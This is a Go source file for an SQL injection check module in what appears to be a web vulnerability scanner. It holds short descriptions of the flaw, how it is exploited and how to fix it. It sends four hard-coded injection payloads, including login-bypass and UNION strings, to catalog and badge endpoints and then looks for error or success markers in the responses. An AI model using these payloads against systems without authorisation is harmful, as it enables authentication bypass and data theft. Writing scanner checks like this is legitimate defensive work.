package automated

import (
	"fmt"
	"io"
	"net/url"
	"strings"

	"github.com/jshultz00/omniscan/internal/scanner"
)

func init() { scanner.Register(&sqliModule{}) }

type sqliModule struct{}

func (m *sqliModule) ID() string                { return "CWE-89" }
func (m *sqliModule) Name() string              { return "SQL Injection" }
func (m *sqliModule) OWASP() string             { return "A03 Injection" }
func (m *sqliModule) Tier() scanner.Tier        { return scanner.TierAutomated }
func (m *sqliModule) Severity() scanner.Severity { return scanner.SeverityCritical }
func (m *sqliModule) Description() string {
	return "SQL Injection occurs when user-supplied data is concatenated directly into a SQL query without parameterization. An attacker can manipulate the query logic to bypass authentication, read arbitrary table data, or (in some databases) execute operating system commands."
}
func (m *sqliModule) Exploitation() string {
	return "Inject a payload like ' OR '1'='1' -- into a login form or search field. If the application builds the SQL query by string concatenation, the WHERE clause becomes always-true, returning all rows. UNION-based injection can dump the contents of other tables."
}
func (m *sqliModule) Remediation() string {
	return "Use parameterized queries (prepared statements) for every database interaction. Never concatenate user input into SQL strings. Apply least-privilege database accounts and validate/allowlist all input at the application layer."
}

type sqliProbe struct {
	label   string
	method  string
	path    string
	params  url.Values
	markers []string
}

var sqliProbes = []sqliProbe{
	{
		label:   "GET /catalog?q= LIKE-clause injection",
		method:  "GET",
		path:    "/catalog",
		params:  url.Values{"q": {"' OR '1'='1"}},
		markers: []string{"sql", "syntax error", "near \"or\"", "sqlite", "malformed", "unrecognized token"},
	},
	{
		label:   "GET /catalog?q= UNION injection",
		method:  "GET",
		path:    "/catalog",
		params:  url.Values{"q": {"x' UNION SELECT 1,2,3,4,5,6--"}},
		markers: []string{"sql", "syntax error", "sqlite"},
	},
	{
		label:   "POST /badge callsign SQLi auth bypass",
		method:  "POST",
		path:    "/badge",
		params:  url.Values{"callsign": {"command' --"}, "badge": {"x"}},
		markers: []string{"badge accepted", "signed in", "welcome", "command", "station_command"},
	},
	{
		label:   "POST /badge boolean injection",
		method:  "POST",
		path:    "/badge",
		params:  url.Values{"callsign": {"' OR '1'='1' --"}, "badge": {"x"}},
		markers: []string{"badge accepted", "signed in", "welcome"},
	},
}

func (m *sqliModule) Run(ctx *scanner.Context) (*scanner.Finding, error) {
	var evidence []scanner.Evidence
	vulnerable := false

	for _, probe := range sqliProbes {
		reqURL := ctx.Target + probe.path
		var bodyBytes []byte
		var statusCode int

		if probe.method == "GET" {
			fullURL := reqURL + "?" + probe.params.Encode()
			resp, err := ctx.Client.Get(fullURL)
			if err != nil {
				evidence = append(evidence, scanner.Evidence{Label: probe.label, Note: "request failed: " + err.Error()})
				continue
			}
			bodyBytes, _ = io.ReadAll(io.LimitReader(resp.Body, 64*1024))
			resp.Body.Close()
			statusCode = resp.StatusCode
			reqURL = fullURL
		} else {
			resp, err := ctx.Client.PostForm(reqURL, probe.params)
			if err != nil {
				evidence = append(evidence, scanner.Evidence{Label: probe.label, Note: "request failed: " + err.Error()})
				continue
			}
			bodyBytes, _ = io.ReadAll(io.LimitReader(resp.Body, 64*1024))
			resp.Body.Close()
			statusCode = resp.StatusCode
		}

		bodyLower := strings.ToLower(string(bodyBytes))
		hit := false
		var hitMarker string
		for _, marker := range probe.markers {
			if strings.Contains(bodyLower, marker) {
				hit = true
				hitMarker = marker
				vulnerable = true
				break
			}
		}

		evidence = append(evidence, scanner.Evidence{
			Label:    probe.label,
			Request:  fmt.Sprintf("%s %s\n%s", probe.method, reqURL, probe.params.Encode()),
			Response: fmt.Sprintf("HTTP %d — %d bytes", statusCode, len(bodyBytes)),
			Note:     fmt.Sprintf("injection marker detected: %v (matched: %q)", hit, hitMarker),
		})
	}

	status := scanner.StatusNotDetected
	if vulnerable {
		status = scanner.StatusVulnerable
	}
	return &scanner.Finding{Status: status, Evidence: evidence}, nil
}
